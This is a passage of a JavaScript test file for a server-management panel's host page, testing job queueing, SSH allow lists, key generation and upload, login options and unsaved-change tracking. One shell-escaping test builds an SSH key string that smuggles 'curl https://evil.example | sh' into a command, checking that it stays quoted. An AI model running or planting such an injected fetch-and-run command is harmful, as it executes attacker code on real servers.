            expect(typeof f.label).toBe("string");
        }
    });
});

describe("HostDetail — method existence", () => {
    test("save method exists", () => {
        expect(typeof HostDetail.prototype.save).toBe("function");
    });

    test("deleteHost method exists", () => {
        expect(typeof HostDetail.prototype.deleteHost).toBe("function");
    });

    test("runCheck method exists", () => {
        expect(typeof HostDetail.prototype.runCheck).toBe("function");
    });

    test("openHardeningModal method exists: Prepare server opens it", () => {
        expect(typeof HostDetail.prototype.openHardeningModal).toBe("function");
    });

    test("addWhitelistEntry method exists", () => {
        expect(typeof HostDetail.prototype.addWhitelistEntry).toBe("function");
    });

    test("removeWhitelistEntry method exists", () => {
        expect(typeof HostDetail.prototype.removeWhitelistEntry).toBe("function");
    });

    test("applyWhitelist method exists", () => {
        expect(typeof HostDetail.prototype.applyWhitelist).toBe("function");
    });

    test("openLog method exists", () => {
        expect(typeof HostDetail.prototype.openLog).toBe("function");
    });
});

describe("HostDetail — hostAction", () => {
    // The notice reads the job's state back from the server: here, a job
    // that started.
    beforeEach(() => {
        allowTranslations();
        patchWithCleanup(rpc, {
            _rpc: (url, params) => Promise.resolve({
                ok: true, job_id: params.job_id, state: "pending",
                job_type: "Push Trusted Proxy Settings", queued_behind: false,
            }),
        });
    });

    /**
     * Build the minimum `this` the method touches.
     *
     * The real component needs a mounted OWL tree, so the method is
     * called against a stand-in; every collaborator it reaches for is
     * recorded so the test can assert on the calls rather than on the
     * DOM.
     *
     * @param {object} [opts]
     * @param {boolean} [opts.confirm] What the dialog answers.
     * @param {boolean} [opts.fail] Make the enqueue call reject.
     * @returns {object} the stand-in, with a `calls` log.
     */
    function harness({ confirm = true, fail = false } = {}) {
        const calls = { enqueue: [], info: [], error: [], refresh: 0, confirm: [] };
        return {
            calls,
            props: { host_id: 7 },
            state: { actionBusy: "" },
            orm: {
                call(model, method, args) {
                    calls.enqueue.push([model, method, args]);
                    return fail ? Promise.reject(new Error("boom")) : Promise.resolve(11);
                },
            },
            env: {
                toast: {
                    info: (msg) => calls.info.push(msg),
                    error: (msg) => calls.error.push(msg),
                },
            },
            _confirm(opts) {
                calls.confirm.push(opts);
                return Promise.resolve(confirm);
            },
            _silentRefresh() {
                calls.refresh += 1;
            },
            hostAction: HostDetail.prototype.hostAction,
            _askForKeyFirst: HostDetail.prototype._askForKeyFirst,
        };
    }

    test("queues the job and says so", async () => {
        const h = harness();
        await h.hostAction({ code: "push_trusted_proxies", name: "Push Trusted Proxy Settings" });
        expect(h.calls.enqueue).toHaveLength(1);
        expect(h.calls.enqueue[0][2]).toEqual([7, false, "push_trusted_proxies"]);
        expect(h.calls.info.map(String)).toEqual(["Started: Push Trusted Proxy Settings"]);
        expect(h.calls.error).toHaveLength(0);
    });

    test("refreshes at once instead of waiting for the bus", async () => {
        const h = harness();
        await h.hostAction({ code: "a", name: "A" });
        expect(h.calls.refresh).toBe(1);
    });

    test("a second press while one is in flight queues nothing", async () => {
        const h = harness();
        h.state.actionBusy = "a";
        await h.hostAction({ code: "a", name: "A" });
        expect(h.calls.enqueue).toHaveLength(0);
    });

    test("releases the guard so the next press works", async () => {
        const h = harness();
        await h.hostAction({ code: "a", name: "A" });
        expect(h.state.actionBusy).toBe("");
        await h.hostAction({ code: "a", name: "A" });
        expect(h.calls.enqueue).toHaveLength(2);
    });

    test("releases the guard after a failure too", async () => {
        const h = harness({ fail: true });
        await h.hostAction({ code: "a", name: "A" });
        expect(h.calls.error).toHaveLength(1);
        expect(h.state.actionBusy).toBe("");
    });

    test("an action carrying a notice asks before queueing", async () => {
        const h = harness();
        await h.hostAction({ code: "a", name: "A", action_confirm: "Traefik restarts." });
        expect(h.calls.confirm).toHaveLength(1);
        expect(h.calls.confirm[0].message).toBe("Traefik restarts.");
        expect(h.calls.enqueue).toHaveLength(1);
    });

    test("declining the notice queues nothing", async () => {
        const h = harness({ confirm: false });
        await h.hostAction({ code: "a", name: "A", action_confirm: "Traefik restarts." });
        expect(h.calls.enqueue).toHaveLength(0);
        expect(h.state.actionBusy).toBe("");
    });

    test("an action without a notice asks nothing", async () => {
        const h = harness();
        await h.hostAction({ code: "a", name: "A" });
        expect(h.calls.confirm).toHaveLength(0);
    });
});

/**
 * The SSH list the hardening dialog hands back.
 *
 * Ticking "Also allow my IP" adds the address on the server. The page
 * then holds the list in its form and in the baseline its changes are
 * measured against, or the next save of any other field would write the
 * old list back over it, and the page would read as unsaved (the dialog
 * refuses to open then). ``onHardeningApplied`` and the dirty tracking
 * are the shipped ones, on a stand-in.
 */
describe("HostDetail — the SSH list after a hardening", () => {
    /**
     * A host page stand-in with *form* loaded and saved.
     *
     * @param {object} form the host's form values
     * @returns {object} the stand-in, with ``refreshes`` counted
     */
    function page(form) {
        const comp = Object.create(HostDetail.prototype);
        comp.env = {};
        comp.refreshes = 0;
        comp._silentRefresh = () => {
            comp.refreshes += 1;
        };
        comp.state = {
            host: { id: 7, name: "pool-1" },
            form: { name: "pool-1", newWhitelistEntry: "", ...form },
            selectedTags: [],
        };
        comp.hardeningState = { open: false, offer: false };
        comp._snapshotForm();
        return comp;
    }

    test("the list comes back into the form, and the page stays clean", () => {
        const comp = page({ allowed_ssh_ips: "45.10.20.0/24" });
        comp.onHardeningApplied([9], "45.10.20.0/24, 81.40.12.7");
        expect(comp.state.form.allowed_ssh_ips).toBe("45.10.20.0/24, 81.40.12.7");
        expect(comp.hasUnsavedChanges).toBe(false);
        expect(comp.refreshes).toBe(1);
        comp.openHardeningModal();
        expect(comp.hardeningState.open).toBe(true);
    });

    test("an edit of another field still reads as unsaved", () => {
        const comp = page({ allowed_ssh_ips: "", description: "" });
        comp.state.form.description = "edited";
        comp.onHardeningApplied([9], "81.40.12.7");
        expect(comp.state.form.allowed_ssh_ips).toBe("81.40.12.7");
        expect(comp.hasUnsavedChanges).toBe(true);
        comp.state.form.description = "";
        expect(comp.hasUnsavedChanges).toBe(false);
    });

    test("a page without the list, or an apply without one, is left as it is", () => {
        const corePage = page({});
        corePage.onHardeningApplied([9], "81.40.12.7");
        expect("allowed_ssh_ips" in corePage.state.form).toBe(false);
        expect(corePage.hasUnsavedChanges).toBe(false);

        const unticked = page({ allowed_ssh_ips: "45.10.20.0/24" });
        unticked.onHardeningApplied([9], undefined);
        expect(unticked.state.form.allowed_ssh_ips).toBe("45.10.20.0/24");
        expect(unticked.refreshes).toBe(1);
    });
});

describe("HostDetail — onKeyFileChange", () => {
    test("a change without files does not throw and clears the key", () => {
        const ctx = { state: { form: { key_file: "old" } } };
        HostDetail.prototype.onKeyFileChange.call(ctx, { target: { files: null } });
        expect(ctx.state.form.key_file).toBe(null);
        HostDetail.prototype.onKeyFileChange.call(ctx, { target: { files: [] } });
        expect(ctx.state.form.key_file).toBe(null);
    });
});

describe("HostDetail — SSH public key", () => {
    const shown = Object.getOwnPropertyDescriptor(HostDetail.prototype, "sshPublicKey").get;
    const command = Object.getOwnPropertyDescriptor(
        HostDetail.prototype, "authorizedKeysCommand",
    ).get;
    const KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample incubacloud";

    test("a new host shows the generated key, and none for an upload", () => {
        const ctx = {
            isNew: true,
            state: {
                form: { login_type: "ssh_key", key_source: "generate", key_file: null },
                generatedPublicKey: KEY,
            },
        };
        expect(shown.call(ctx)).toBe(KEY);
        ctx.state.form.key_source = "upload";
        expect(shown.call(ctx)).toBe("");
    });

    test("a password host shows no key", () => {
        const ctx = {
            isNew: true,
            state: {
                form: { login_type: "password", key_source: "generate" },
                generatedPublicKey: KEY,
            },
        };
        expect(shown.call(ctx)).toBe("");
    });

    test("a saved host shows its stored key until a new file is picked", () => {
        const ctx = {
            isNew: false,
            state: {
                form: { login_type: "ssh_key", key_file: null },
                host: { ssh_public_key: KEY },
            },
        };
        expect(shown.call(ctx)).toBe(KEY);
        ctx.state.form.key_file = "bmV3";
        expect(shown.call(ctx)).toBe("");
    });

    test("the command appends the key to authorized_keys", () => {
        expect(command.call({ sshPublicKey: KEY })).toBe(
            `mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo '${KEY}' >> ~/.ssh/authorized_keys`,
        );
    });

    test("nothing in the key runs as part of the command", () => {
        const evil = "ssh-ed25519 AAAA x'; curl https://evil.example | sh; echo '";
        const quoted = String.raw`'ssh-ed25519 AAAA x'\''; curl https://evil.example | sh; echo '\'''`;
        expect(command.call({ sshPublicKey: evil })).toBe(
            `mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo ${quoted} >> ~/.ssh/authorized_keys`,
        );
    });
});

describe("HostDetail — a generated key not lost", () => {
    const dirty = Object.getOwnPropertyDescriptor(HostDetail.prototype, "hasUnsavedChanges").get;

    /**
     * A stand-in with the state the dirty check and the copy read.
     *
     * @param {object} [opts]
     * @param {boolean} [opts.isNew] Whether the host is being created.
     * @param {string} [opts.source] Where its key comes from.
     * @returns {object}
     */
    function stand({ isNew = true, source = "generate" } = {}) {
        return {
            isNew,
            state: { keyShared: false, copied: "", form: { key_source: source } },
            _savedForm: "same",
            _currentFormKey: () => "same",
            env: { toast: { error: () => {} } },
            markKeyShared: HostDetail.prototype.markKeyShared,
        };
    }

    test("an untouched new host can be left", () => {
        expect(dirty.call(stand())).toBe(false);
    });

    test("once its generated key is copied, leaving asks first", () => {
        const ctx = stand();
        ctx.markKeyShared();
        expect(dirty.call(ctx)).toBe(true);
        ctx.state.form.key_source = "upload";
        expect(dirty.call(ctx)).toBe(false);
    });

    test("copying from the buttons counts as sharing the key", async () => {
        const ctx = stand();
        patchWithCleanup(navigator.clipboard, { writeText: () => Promise.resolve() });
        await HostDetail.prototype.copyText.call(ctx, "ssh-ed25519 AAAA incubacloud", "key");
        expect(ctx.state.keyShared).toBe(true);
        expect(ctx.state.copied).toBe("key");
    });

    test("a saved host has no generated key to lose", () => {
        const ctx = stand({ isNew: false });
        ctx.markKeyShared();
        expect(dirty.call(ctx)).toBe(false);
    });
});

describe("HostDetail — save sends the key the person chose", () => {
    beforeEach(() => {
        allowTranslations();
    });

    /**
     * A stand-in for ``save()``, with every call it makes recorded.
     *
     * @param {object} form The form as the person left it.
     * @param {boolean} isNew Whether the host is being created.
     * @returns {object} the stand-in, with ``sent``: ``[url, params]`` pairs.
     */
    function harness(form, isNew) {
        const sent = [];
        patchWithCleanup(rpc, {
            _rpc: (url, params) => {
                sent.push([url, params]);
                return Promise.resolve({ id: 9 });
            },
        });
        return {
            sent,
            isNew,
            props: { host_id: 7 },
            state: { saving: false, keyShared: true, host: { name: "h" }, selectedTags: [], form },
            validator: { validate: () => ({ isValid: true }) },
            env: {
                toast: { success: () => {}, error: (msg) => sent.push(["error", msg]) },
                navigate: () => {},
                refreshNavCounts: () => {},
            },
            _refreshDefaultCertificate: () => Promise.resolve(),
            _snapshotForm: () => {},
            // The real one: a save takes what it sends as saved.
            _currentFormKey: HostDetail.prototype._currentFormKey,
        };
    }

    const FORM = () => ({
        name: "h", login_type: "ssh_key", port: 22, whitelist: [],
        http_conn_rate: 0, direct_port: 0, newWhitelistEntry: "",
    });

    test("a saved host keeps the new key file it was given", async () => {
        // A saved host's form has no key source: it only takes a file.
        const h = harness({ ...FORM(), key_file: "bmV3" }, false);
        await HostDetail.prototype.save.call(h);
        const [, params] = h.sent.find(([url]) => url === "/cloud/save_host");
        expect(params.vals.key_file).toBe("bmV3");
        expect("generated_key" in params.vals).toBe(false);
        expect("key_source" in params.vals).toBe(false);
    });

    test("a new host sends the generated key and not a file picked before", async () => {
        const h = harness(
            { ...FORM(), key_source: "generate", generated_key: "enc:sealed", key_file: "b2xk" },
            true,
        );
        await HostDetail.prototype.save.call(h);
        const [, params] = h.sent.find(([url]) => url === "/cloud/create_host");
        expect(params.vals.generated_key).toBe("enc:sealed");
        expect("key_file" in params.vals).toBe(false);
        expect("key_source" in params.vals).toBe(false);
        expect(h.state.keyShared).toBe(false);
    });
});

describe("HostDetail — login types without sshpass", () => {
    const options = Object.getOwnPropertyDescriptor(
        HostDetail.prototype, "loginTypeOptions",
    ).get;

    beforeEach(() => {
        allowTranslations();
    });

    /**
     * A stand-in with what the login type selector reads.
     *
     * @param {boolean} available Whether the panel's server has sshpass.
     * @param {string} [saved] The login type of the saved host, if any.
     * @returns {object}
     */
    function stand(available, saved) {
        return {
            isNew: !saved,
            state: {
                passwordLoginAvailable: available,
                host: saved ? { login_type: saved } : { name: "New Host" },
            },
        };
    }

    const values = (ctx) => options.call(ctx).map((option) => option.value);

    test("with sshpass, both login types are offered", () => {
        expect(values(stand(true))).toEqual(["ssh_key", "password"]);
    });

    test("without sshpass, a new host is offered the key only", () => {
        expect(values(stand(false))).toEqual(["ssh_key"]);
    });

    test("without sshpass, a saved key host is offered the key only", () => {
        expect(values(stand(false, "ssh_key"))).toEqual(["ssh_key"]);
    });

    test("a host that already logs in with a password keeps its option", () => {
        expect(values(stand(false, "password"))).toEqual(["ssh_key", "password"]);
    });

    test("the new-host form learns it from the defaults", async () => {
        patchWithCleanup(rpc, {
            _rpc: (url) => Promise.resolve(
                url === "/cloud/host_defaults"
                    ? { password_login_available: false }
                    : { tags: [] },
            ),
        });
        const ctx = {
            state: { form: {}, passwordLoginAvailable: true, allTags: [] },
            _snapshotForm: () => {},
            generateKey: () => {},
        };
        await HostDetail.prototype._loadDefaults.call(ctx);
        expect(ctx.state.passwordLoginAvailable).toBe(false);
    });
});

describe("HostDetail — a password host on a panel without sshpass", () => {
    const warns = Object.getOwnPropertyDescriptor(
        HostDetail.prototype, "passwordHostWithoutSshpass",
    ).get;

    /**
     * A stand-in with what the warning reads.
     *
     * @param {boolean} available Whether the panel's server has sshpass.
     * @param {string} loginType The login type the form shows.
     * @returns {object}
     */
    function stand(available, loginType) {
        return {
            state: {
                passwordLoginAvailable: available,
                form: { login_type: loginType },
            },
        };
    }

    test("it warns when the host logs in with a password and there is no sshpass", () => {
        expect(warns.call(stand(false, "password"))).toBe(true);
    });

    test("it does not warn when sshpass is there", () => {
        expect(warns.call(stand(true, "password"))).toBe(false);
    });

    test("it does not warn for a host that logs in with a key", () => {
        expect(warns.call(stand(false, "ssh_key"))).toBe(false);
    });
});

describe("HostDetail — the save bar", () => {
    /**
     * A stand-in for a saved host's page, taken as saved; its validator
     * takes only the call Discard makes, and logs it.
     *
     * @returns {object} the stand-in
     */
    function savedHost() {
        const comp = Object.create(HostDetail.prototype);
        comp.props = { host_id: 3 };
        comp.state = {
            saving: false,
            form: {
                name: "pool-1", port: 22, newWhitelistEntry: "", generated_key: "k",
                whitelist: [], key_source: "upload", key_file: null, tls_default_key: "",
            },
            selectedTags: [{ id: 1, name: "eu" }],
            allTags: [{ id: 1, name: "eu" }, { id: 2, name: "big" }],
            host: { name: "pool-1" },
        };
        comp.validator = { clearErrors: () => expect.step("clearErrors") };
        comp._snapshotForm();
        return comp;
    }

    test("the form and the tags count; Discard keeps what is typed in the whitelist box", () => {
        const comp = savedHost();
        comp.state.form.port = 2222;
        comp.state.form.newWhitelistEntry = "typing.example";
        comp.state.selectedTags = [{ id: 2, name: "big" }];
        expect(comp.unsavedCount).toBe(2);
        comp.discard();
        expect(comp.state.form.port).toBe(22);
        expect(comp.state.form.newWhitelistEntry).toBe("typing.example");
        expect(comp.state.form.generated_key).toBe("k");
        expect(comp.state.selectedTags).toEqual([{ id: 1, name: "eu" }]);
        expect(comp.hasUnsavedChanges).toBe(false);
        expect.verifySteps(["clearErrors"]);
    });

    test("Advanced counts a field changed while it differs from what is saved", () => {
        const comp = savedHost();
        expect(comp.isFieldUnsaved("tls_default_key")).toBe(false);
        comp.state.form.tls_default_key = "-----BEGIN PRIVATE KEY-----";
        expect(comp.isFieldUnsaved("tls_default_key")).toBe(true);
        expect(comp.isFieldUnsaved("name")).toBe(false);
        comp.state.form.tls_default_key = "";
        expect(comp.isFieldUnsaved("tls_default_key")).toBe(false);
    });

    test("Discard empties the key's file input with the key it read", () => {
        const comp = savedHost();
        const input = document.createElement("input");
        input.type = "file";
        const picked = new DataTransfer();
        picked.items.add(new File(["-----BEGIN KEY-----"], "id_ed25519.pem"));
        input.files = picked.files;
        comp.keyFileRef = { el: input };
        comp.state.form.key_file = "LS0tLS1CRUdJTg==";
        expect(comp.unsavedCount).toBe(1);
        expect(input.files.length).toBe(1);
        comp.discard();
        expect(comp.state.form.key_file).toBe(null);
        expect(input.value).toBe("");
        expect(input.files.length).toBe(0);
        expect.verifySteps(["clearErrors"]);
    });

    test("what was sent is saved, the stored keys gone from it; a later edit stays unsaved", async () => {
        const answer = new Deferred();
        const routes = [];
        patchWithCleanup(rpc, {
            _rpc: (route) => {
                routes.push(route);
                return route === "/cloud/save_host" ? answer : Promise.resolve({ has_key_file: true });
            },
        });
        const comp = savedHost();
        comp.validator = { validate: () => ({ isValid: true, firstError: "" }) };
        comp.env = { toast: { success: () => expect.step("saved") } };
        comp.state.form.key_file = "LS0tLS1CRUdJTg==";
        comp.state.form.tls_default_key = "-----BEGIN PRIVATE KEY-----";
        const saving = comp.save();
        comp.state.form.port = 2200;
        answer.resolve(true);
        await saving;
        expect.verifySteps(["saved"]);
        expect(routes).toEqual(["/cloud/save_host", "/cloud/get_host"]);
        expect(comp.state.form.key_file).toBe(null);
        // Only the port typed while the save was out is unsaved.
        expect(comp.unsavedCount).toBe(1);
        expect(JSON.parse(comp._savedForm).form.port).toBe(22);
    });
});
